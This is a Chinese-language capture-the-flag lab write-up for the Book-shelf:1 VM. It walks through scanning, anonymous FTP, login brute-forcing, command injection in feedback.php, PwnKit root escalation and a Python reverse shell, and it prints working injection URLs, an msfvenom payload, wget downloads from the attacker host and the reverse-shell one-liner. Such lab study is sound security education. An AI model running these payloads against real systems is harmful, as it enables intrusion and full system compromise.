---
title: "Book-shelf:1 靶场安全报告"
category: 计算机学习与实验
tags:
  - 实验记录
  - 网络安全
  - 靶场
  - Book Shelf
slug: book-shelf-1
translationKey: book-shelf-1
routeName: book-shelf-1
draft: false
---

## 一、实验环境信息汇总

### 1.1 攻击机与目标机信息

|**设备**|**操作系统**|**IP 地址**|
|---|---|---|
|攻击机|Kali Linux|192.168.153.130|
|目标机|Linux（待确认）|192.168.153.0（某一台机器）|

### 1.2 靶场网络拓扑

```text
Windows 物理主机
                  |
          VMware Workstation
                  |
              VMnet8 NAT
          192.168.153.0/24
                  |
          +-------+-------+
          |               |
      Kali Linux       Linux 靶机
  192.168.153.130   192.168.153.0
      攻击机       机器IP位置，需后期扫描
```

## 二、主机发现与目标确认

### 2.1 Nmap 主机发现

由于实验开始时并不知道目标靶机的具体 IP 地址，因此需要先对整个 VMware NAT 网段进行主机发现

本次使用 Nmap 的 `-sn` 参数，仅进行主机发现，不进行常规端口扫描

**执行命令：**

```bash
sudo nmap -sn -T4 192.168.153.0/24
```

**参数说明：**

|**参数**|**作用**|
|---|---|
|sudo|使用管理员权限执行|
|nmap|网络扫描工具|
|-sn|仅进行主机发现|
|-T4|使用较快的扫描时序|
|192.168.153.0/24|指定扫描网段|

**扫描结果：**

![实验截图 1](./photos/book_shelf_1_1.png)

上图中可以看到内网中一共存活了5台机器，对应的内容可以总结成以下几点

- **192.168.153.1**（网关/VMware NAT 常见地址） 

- **192.168.153.2**（VMware 虚拟网卡/DHCP 常见） 

- **192.168.153.137**（另一台虚拟机） 

- **192.168.153.254**（网关或 DHCP 保留地址） 

- **192.168.153.130**（你 Kali 自己）

所以真正"别的活着机器"主要是 **.137**，另外 .1/.2/.254 一般是虚拟网络设施（网关、DHCP、宿主虚拟网卡），也算在线但不算我们要打的靶机

## 三、端口扫描与服务信息收集

### 3.1 全 TCP 端口扫描

在确定目标主机 IP 地址之后，需要进一步了解目标主机开放了哪些网络服务

本次使用 Nmap 对目标主机的全部 TCP 端口进行扫描

**执行命令：**

```bash
nmap -sV -sC -p- 192.168.153.137
```

**参数说明：**

|**参数**|**作用**|
|---|---|
|-sV|探测开放端口的服务及版本|
|-sC|执行 Nmap 默认 NSE 脚本|
|-p-|扫描全部 TCP 端口（1-65535）|

### 3.2 开放端口与服务版本识别

**关键扫描结果：**

![实验截图 2](./photos/book_shelf_1_2.png)

根据扫描结果，目标主机开放了以下 TCP 端口：

|**端口**|**服务**|**版本或识别信息**|
|---|---|---|
|21/tcp|FTP|vsftpd 2.0.8 or later|
|22/tcp|SSH|OpenSSH 7.9p1 Debian 10+deb10u2|
|80/tcp|HTTP|Apache httpd 2.4.38 (Debian)|
|3306/tcp|MySQL|MySQL|
|33060/tcp|MySQL X|MySQL X Protocol|

其他扫描信息：

- 目标主机处于在线状态

- 65530 个 TCP 端口被识别为关闭状态

- MAC 地址：00:0C:29:51:14:29

- 操作系统初步识别为 Linux

### 3.3 FTP 服务信息分析

目标主机的 21 端口开放 FTP 服务

Nmap 默认脚本检测结果显示：

```text
ftp-anon: Anonymous FTP login allowed
```

这表明 FTP 服务允许匿名用户登录

同时，扫描结果中发现一个文件：

```text
webpass.txt
```

文件大小为 5956 Bytes

**初步分析：**

FTP 服务允许匿名访问，可能导致未经身份认证的用户读取服务器上的文件

其中 `webpass.txt` 文件值得进一步调查，但目前尚未确认其具体内容及是否包含有效凭据

### 3.4 SSH 服务信息分析

目标主机的 22 端口开放 SSH 服务

服务识别结果：

```text
OpenSSH 7.9p1 Debian 10+deb10u2
```

说明目标主机提供 SSH 远程管理功能

后续可以进一步检查 SSH 的认证方式、访问控制及配置安全性

### 3.5 HTTP 服务信息分析

目标主机的 80 端口开放 HTTP 服务

服务识别结果：

```text
Apache httpd 2.4.38 (Debian)
```

Nmap 同时获取到网站标题：

```text
Book Shelf
```

另外，robots.txt 检测结果显示存在一条 disallowed entry，说明网站配置了禁止搜索引擎索引的路径

该路径需要进一步读取 robots.txt 文件后确认

### 3.6 MySQL 服务信息分析

目标主机的 3306 端口开放 MySQL 服务

扫描结果：

```text
3306/tcp open mysql MySQL (unauthorized)
```

另外，33060 端口开放 MySQL X Protocol 服务

**初步分析：**

目标主机同时开放传统 MySQL 服务和 MySQL X Protocol 监听端口

目前只能确认服务处于监听状态，尚未验证数据库认证机制、账户权限及外部访问限制

## 四、Web 信息收集与目录枚举

### 4.1 Web 服务基本信息

在确认目标主机开放 HTTP 服务之后，进一步对网站进行信息收集

目标地址：

```text
http://192.168.153.137/
```

当前已知信息：

|**项目**|**内容**|
|---|---|
|Web 服务器|Apache|
|服务器版本|2.4.38|
|操作系统标识|Debian|
|网站标题|Book Shelf|
|Web 端口|80/tcp|

### 4.2 DIRB 目录扫描

为了进一步发现网站中可能存在的隐藏目录及文件，使用 DIRB 工具进行目录枚举

**执行命令：**

```bash
dirb http://192.168.153.137/ \
/usr/share/wordlists/dirb/common.txt
```

**扫描参数：**

|**项目**|**内容**|
|---|---|
|工具|DIRB v2.22|
|目标地址|http://192.168.153.137/|
|字典|common.txt|
|字典路径|/usr/share/wordlists/dirb/common.txt|
|字典数量|4612|

**扫描结果：**

![实验截图 3](./photos/book_shelf_1_3.png)

### 4.3 robots.txt 信息分析

DIRB 发现：

```text
http://192.168.153.137/robots.txt
```

HTTP 状态码：

```text
200 OK
```

说明该文件可以正常访问

![实验截图 4](./photos/book_shelf_1_4.png)

重点关注：

- `404`：网站不存在的页面，可能存在有价值的错误页面信息

- `Developer`：可能提示开发者相关页面或资源

- `Try Harder`：提示你不要只停留在当前发现的信息上

### 4.4 目录结构与敏感资源发现

DIRB 在扫描过程中发现以下目录路径：

```text
/root/
    |
    +-- images/
          |
          +-- os/
                |
                +-- Documents/
                |
                +-- Downloads/
                |
                +-- Home/
                |
                +-- Images/
```

另外，还发现：

|**路径**|**状态码**|**说明**|
|---|---|---|
|/index.html|200|页面正常响应|
|/robots.txt|200|robots 文件可访问|
|/root/|待确认|发现目录路径|
|/root/images/|待确认|发现子目录|
|/root/images/os/|待确认|发现子目录|
|/server-status|403|当前访问被拒绝|

**初步分析：**

`/root/` 目录及其下级路径值得进一步调查，需要确认这些目录是否允许浏览、是否存在可直接访问的文件，以及是否暴露了不应该公开的资源

## 五、漏洞分析与验证

### 5.1 FTP 匿名访问

**目的**：验证 21 端口 FTP 服务的匿名访问边界，确认可读取的资源范围与是否可写

**执行命令：**

ftp -n 192.168.153.137

```bash
# 1. 连接 FTP 服务器
# -n：禁止 FTP 客户端自动登录，后续手动提供用户名和密码
# 192.168.153.137：目标 FTP 服务器的 IP 地址
ftp -n 192.168.153.137

# 2. 使用匿名账户进行身份认证
# user：FTP 身份认证命令，用于提交用户名
# anonymous：匿名账户名称
ftp> user anonymous

# 3. 根据服务器提示输入密码
# 如果服务器允许匿名登录，则认证成功
# 230 Login successful. 表示身份认证通过

# 4. 查看 FTP 服务器当前目录下的文件
ftp> ls

# 5. 下载指定文件到 Kali 本地
# get：从 FTP 服务器下载文件
# webpass.txt：目标文件名称
ftp> get webpass.txt

# 6. 退出 FTP 客户端
ftp> quit
```

**实际结果：**

![实验截图 5](./photos/book_shelf_1_5.png)

### 5.2 webpass 文件信息分析

发现目录底下有个`webpass.txt`文件，看到权限为`-rw-r--r--`

**简单来说：文件所有者可以读取和修改文件，其他用户只能读取，所有人都不能直接执行这个文件**

完整操作流程如下：

```bash
# FTP 内部执行
ftp> get webpass.txt

# 退出 FTP
ftp> quit

# 回到 Kali Shell，确认文件存在
ls -l webpass.txt

# 查看文件内容
cat webpass.txt
```

**实际内容如下：**

![实验截图 6](./photos/book_shelf_1_6.png)

最终可以发现`webpass.txt`貌似是一个字典

### 5.3 查看 Web 源码

访问之前使用 DIRB 的扫描后的发现登录页面：

![实验截图 7](./photos/book_shelf_1_7.png)

右击查看源码之后，发现有一个base64编码的注释

![实验截图 8](./photos/book_shelf_1_8.png)

提取这个编码之后，使用kali自带工具去进行解码可得

![实验截图 9](./photos/book_shelf_1_9.png)

发现是一个GitHub网址，https://github.com/sec-behealthy

访问这个网址后发现有一个public仓库，里面有一个`username.txt`

![实验截图 10](./photos/book_shelf_1_10.png)

可得知网站的用户名大概率是`username`

再次结合这个之前的`webpass.txt` 字典

在开始爆破之前，需要添加正确的密码：

（不知道是作者漏了还是啥的，实际的密码有一个大小写不一样，所以需要手动添加一下）

直接在 Kali 终端输入：

```bash
echo 'KeepR3ading@b00ks' >> /tmp/webpass.txt
```

也可以看一下最后几行，有没有添加成功

```bash
tail /tmp/webpass.txt
```

**实际回显如下即可**

![实验截图 11](./photos/book_shelf_1_11.png)

#### 5.3.1 Burpsuite截包+密码字典爆破

（1）截取登录的包

![实验截图 12](./photos/book_shelf_1_12.png)

密码选择刚刚下载的`webpass.txt`（前提是你刚刚把正确的密码添加进去，否则是不会成功的）

（2）开始爆破

![实验截图 13](./photos/book_shelf_1_13.png)

（3）最终爆破内容如下

![实验截图 14](./photos/book_shelf_1_14.png)

可以看到这对应的密码就是`KeepR3ading@b00ks`

**注：**这里我没有使用kali自带的那个burpsuite（因为那是社区版本，爆破速度很慢，所以我下面爆破成功的图片就改用了我自己物理机安装的Pro版本，这样会很方便，但是结果都是一样的）

- 对应的安装教程：[点我前往](https://zeyun.org/posts/install_burpsuite/)

### 5.4 验证登录

使用刚刚爆破出来的用户名和密码进行登录网页，可以发现成功跳转登录

用户名：`username`

密码：`KeepR3ading@b00ks`

![实验截图 15](./photos/book_shelf_1_15.png)

## 六、漏洞利用与权限获取

### 6.1 登录后管理面板与功能入口

使用 5.4 得到的凭据登录后，页面跳转至管理面板：

```text
/root/log_in/admin/B00kYouRProFile.php
```

人工浏览该页面，记录到以下功能入口：

|**功能入口**|**指向**|**初步判断**|
|---|---|---|
|Home / Cart|锚点 `#`|暂无实质功能|
|Products|`/root/log_in/admin/fd.php`|产品/列表页，可能存在数据库交互|
|Feedback|`/root/images/os/feedback.php`|反馈页，显示 `Page is under construction`|
|user Info|空链接|暂无实质功能|
|Contact 表单|`/flag.php`|提交 Name / Email / Message|

**初步分析**：登录成功并未直接给出敏感数据，但面板暴露了新的功能页面。其中 `feedback.php` 表现异常（页面未完成），应优先排查

### 6.2 可疑页面 feedback.php 分析

访问 `http://192.168.153.137/root/images/os/feedback.php`，页面仅显示：

![实验截图 16](./photos/book_shelf_1_16.png)

**可疑点**：

- 页面没有任何实际业务功能，属于"半成品"

- 结合之前登录页"源码中藏 base64 注释"的经验，此类页面常在源码里埋藏引导信息

#### 6.2.1 源码审计

**base64 注释泄露参数名**

右键"查看网页源代码"（或在地址栏输入 `view-source:` 前缀），页面源码为：

![实验截图 17](./photos/book_shelf_1_17.png)

对注释内容进行 base64 解码：

![实验截图 18](./photos/book_shelf_1_18.png)

**分析**：得到参数名 **`path`**。这是作者留下的显式引导，说明该页面接受一个名为 `path` 的请求参数

### 6.3 命令注入的手工验证

以下测试可以直接在浏览器地址栏中执行，也可以在Burpsuite里执行

#### 6.3.1 初步猜测：path 是否为文件路径

`path` 字面意思是"路径"，首先验证它是否用于读取文件：

```text
http://192.168.153.137/root/images/os/feedback.php?path=/etc/passwd
```

**实测回显**：页面无任何新增内容（`/etc/passwd` 不是合法命令，未产生标准输出）

![实验截图 19](./photos/book_shelf_1_19.png)

**结论**：不是简单的文件读取；参数被当作**命令**处理

#### 6.3.2 关键转折：id 命令回显

既然可能被当命令执行，改用一条必然产生输出的身份探测命令：

```text
http://192.168.153.137/root/images/os/feedback.php?path=id
```

**实测回显**：

![实验截图 20](./photos/book_shelf_1_20.png)

**分析**：返回的是 `id` 命令的执行结果，且身份为 Web 服务账户 `www-data` —— **命令执行成立**（这是整个渗透过程的转折点）

继续逐条验证命令拼接与敏感信息读取：

|**请求**|**回显**|**结论**|
|---|---|---|
|`?path=whoami`|`www-data`|确认执行身份|
|`?path=pwd`|`/var/www/html/root/images/os`|定位站点物理路径|
|`?path=ls`|`Desktop/Documents/Downloads/Home/Images`|列目录；与前期 DIRB 在 `/root/images/os/` 下发现的子目录结构吻合|
|`?path=uname -a`|`Linux debian 4.19.0-14-amd64 ...`|收集内核版本|
|`?path=cat /etc/passwd`|系统账户列表（含 defender）|敏感文件可读|
|`?path=id;whoami`|两行结果同时出现（如下图所示）|**命令拼接注入成立，RCE 实锤**|

![实验截图 21](./photos/book_shelf_1_21.png)

**结论**：`feedback.php` 的 `path` 参数存在 **OS 命令注入（RCE）**，当前权限为 `www-data`

### 6.4 权限提升

#### 6.4.1 漏洞原理简述

漏洞名称：PwnKit CVE-2021-4034

**核心原理：** 利用 `pkexec` 的参数处理漏洞（CVE-2021-4034，PwnKit），让攻击者以 root 权限执行恶意代码

整个提权过程可以概括为：

1. **权限基础：** `pkexec` 是 Polkit 提供的 SUID-root 程序，运行时具有 root 权限

2. **漏洞原因：** `pkexec` 在处理空参数或异常参数时存在越界处理缺陷，导致环境变量被错误解析

3. **触发机制：** 利用异常的环境变量解析流程，诱导 glibc 加载攻击者指定的恶意共享库（`.so`）

4. **提权结果：** 恶意共享库中的初始化代码以 root 身份执行，最终实现本地权限提升

#### 6.4.2 手动复现步骤

**第 1 步：判断目标是否受影响（可在web上拼接）**

```bash
pkexec --version        # pkexec version 0.105
```

![实验截图 22](./photos/book_shelf_1_22.png)

目的是为了先确认该二进制是否存在已知漏洞，避免盲目尝试

**第 2 步：准备恶意共享库 `payload.so`**（在 Kali 上生成）

```bash
msfvenom -p linux/x64/exec CMD="chmod +s /bin/bash" PrependSetuid=true \
  -f elf-so -o payload.so
```

![实验截图 23](./photos/book_shelf_1_23.png)

**第 3 步：在靶机构造"模块加载"结构（在 Kali 终端敲，但命令发往靶机执行）**

```bash
curl -s -G "http://192.168.153.137/root/images/os/feedback.php" \
  --data-urlencode "path=cd /tmp; rm -rf 'GCONV_PATH=.' exploit payload.so run.py; mkdir -p 'GCONV_PATH=.' exploit; touch 'GCONV_PATH=./exploit'; chmod a+x 'GCONV_PATH=./exploit'; printf 'module  UTF-8//    INTERNAL    ../payload    2\n' > exploit/gconv-modules; wget -q http://192.168.153.130:8000/payload.so -O payload.so; wget -q http://192.168.153.130:8000/run.py -O run.py; ls -l payload.so run.py"
```

检查步骤

```bash
ls -l /tmp/payload.so /tmp/run.py          
#应该显示 465 / 285 字节
curl -I http://127.0.0.1:8000/payload.so   
#应该显示 HTTP/1.0 200
```

![实验截图 24](./photos/book_shelf_1_24.png)

**第 4 步：触发 pkexec（关键动作）**

```bash
curl -s -G "http://192.168.153.137/root/images/os/feedback.php" \
  --data-urlencode "path=cd /tmp && python3 run.py; echo EXIT=$?; ls -l /bin/bash"
```

![实验截图 25](./photos/book_shelf_1_25.png)

**第 5 步：验证提权是否成功&读取 root.txt**

```bash
curl -s -G "http://192.168.153.137/root/images/os/feedback.php" \
  --data-urlencode "path=id; bash -p -c 'id; head -3 /root/root.txt'"
```

![实验截图 26](./photos/book_shelf_1_26.png)

![实验截图 27](./photos/book_shelf_1_27.png)

**实现了什么**：把低权限的 Web 账户 `www-data` 变成 `root`，取得整机控制权

#### 6.4.3 成功获得Flag

```text
Congratulations on Getting Root Privileges!
#恭喜您获得了root权限！

book4["4cyber_sec_kevin4"]
#上面的内容就是Flag
```

### 6.5 反向 Shell（可选）

#### 6.5.1 Kali 开监听

```bash
nc -lvnp 4444
```

![实验截图 28](./photos/book_shelf_1_28.png)

**注：**不需要按下 `Ctrl + C`，新开一个 SSH 窗口连接

#### 6.5.2 RCE 让靶机连回来

在 Kali 终端敲，命令发往靶机执行

```bash
curl -s --max-time 8 -G "http://192.168.153.137/root/images/os/feedback.php" \
  --data-urlencode "path=python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect((\"192.168.153.130\",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call([\"/bin/bash\",\"-i\"])'"
```

**此时 Kali 的 nc 窗口会出现**：

![实验截图 29](./photos/book_shelf_1_29.png)

和上图一样，这就是靶机终端了

#### 6.5.3 升级为完整 TTY

靶机里执行：

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Kali 本地按 `Ctrl+Z` 挂起，然后：

```bash
stty raw -echo; fg
export TERM=xterm
reset
```

![实验截图 30](./photos/book_shelf_1_30.png)

之后 `cd /tmp`、`ls`、`nano run.py` 全都和本地终端一样
